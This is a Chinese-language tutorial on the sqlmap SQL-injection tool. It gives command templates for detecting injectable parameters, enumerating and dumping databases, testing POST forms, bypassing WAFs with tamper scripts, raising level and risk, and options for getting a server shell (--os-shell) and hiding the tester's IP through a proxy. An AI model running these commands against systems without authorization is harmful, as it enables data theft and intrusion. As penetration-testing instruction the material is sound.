# sqlmap

# 参数

![](../assets/1784183433191-7d9a669d-912c-4557-859-9828f387.png)

  

# 使用流程

sqlmap的使用逻辑可以概括为以下流程：

```
1. 检测注入点 → 2. 枚举数据库 → 3. 查看当前库 → 4. 枚举表 → 5. 枚举字段 → 6. 提取数据
```

  

核心命令组合：

```
# 完整流程命令（替换URL即可使用）
python sqlmap.py -u "目标URL" --batch                    # 检测注入
python sqlmap.py -u "目标URL" --dbs --batch              # 枚举数据库
python sqlmap.py -u "目标URL" -D 数据库名 --tables --batch       # 枚举表
python sqlmap.py -u "目标URL" -D 数据库名 -T 表名 --columns --batch   # 枚举字段
python sqlmap.py -u "目标URL" -D 数据库名 -T 表名 -C 字段名 --dump --batch  # 提取数据
```

## 检测注入点

在使用sqlmap测试前，需要先找到带有参数的URL，常见特征：

- `?id=1`
- `?cat=news`
- `?username=admin`
- `?page=2`

```
python3 sqlmap.py -u "http://示例网址/xxx.php?id=1" --batch
```

**执行结果解读**：

```
✅ 成功标志：
parameter 'id' is vulnerable
说明该参数存在SQL注入漏洞

❌ 失败标志：
appears to be not injectable
说明未检测到注入点，可以尝试调整参数
```

## POST请求注入测试

登录框、表单提交等场景使用POST请求，参数不在URL中，需要用`--data`指定提交数据。

##### 方法一：直接指定POST数据

```
python3 sqlmap.py -u "http://示例网址/login.php" --data="username=admin&password=123456" -p username --batch
```

**参数说明**：

- `--data`：指定POST提交的数据
- `-p username`：指定测试username参数

##### 方法二：使用BurpSuite请求包（推荐）

1. 用BurpSuite抓取登录请求
2. 保存请求包为`request.txt`
3. 使用`-r`参数加载：

```
python3 sqlmap.py -r request.txt --batch
```

## 绕过WAF/防护规则

目标网站有防火墙时，直接测试会被拦截。sqlmap提供`--tamper`参数调用绕过脚本。

```
python3 sqlmap.py -u "http://示例网址/test.php?id=1" --tamper space2comment,randomcase --batch
```

##### 常用绕过脚本速查

|   |   |   |
|---|---|---|
|脚本名称|作用|适用场景|
|`space2comment`|用注释符`/ **/`<br><br>替换空格|绕过空格过滤|
|`randomcase`|关键字随机大小写|绕过关键字拦截|
|`charencode`|URL编码payload|绕过字符过滤|
|`base64encode`|Base64编码|绕过特定编码检测|
|`apostrophemask`|用UTF-8字符替换单引号|绕过单引号过滤|

  

```
# 组合使用多个绕过脚本（用逗号分隔）
python sqlmap.py -u "目标URL" --tamper space2comment,randomcase,charencode --batch
```

  

## 探测等级与风险等级

##### --level 参数（1-5）

–level 1 检测Get和Post

–level 2 检测HTTP Cookie

–level 3 检测User-Agent和Referer

–level 4 检测更多 payload

–level 5 检测 HOST 头

```
# 等级1：默认级别，只测试GET/POST参数
python sqlmap.py -u "目标URL" --level 1 --batch

# 等级3：测试Cookie参数
python sqlmap.py -u "目标URL" --level 3 --batch

# 等级5：测试所有请求头（包括User-Agent、Referer等）
python sqlmap.py -u "目标URL" --level 5 --batch
```

##### --risk 参数（1-3）

风险等级越高，测试payload越激进，适合难利用的注入点。

```
# 等级1：默认级别，安全
python sqlmap.py -u "目标URL" --risk 1 --batch

# 等级2：增加基于时间的注入测试
python sqlmap.py -u "目标URL" --risk 2 --batch

# 等级3：增加基于OR的注入测试（可能造成数据修改）
python sqlmap.py -u "目标URL" --risk 3 --batch
```

⚠️**注意：生产环境慎用**`**--risk 3**`**，可能导致数据损坏！**

## 其他实用参数

|   |   |   |
|---|---|---|
|参数|作用|推荐值|
|`--delay 1`|设置请求间隔1秒|避免频繁请求被封IP|
|`--random-agent`|随机生成浏览器UA|绕过UA检测|
|`--threads 5`|设置5线程（最大10）|加快测试速度|
|`--os-shell`|尝试获取服务器Shell|需要高权限|
|`--cookie`|指定Cookie|需要登录的场景|
|`--proxy`|使用代理|隐藏真实IP|
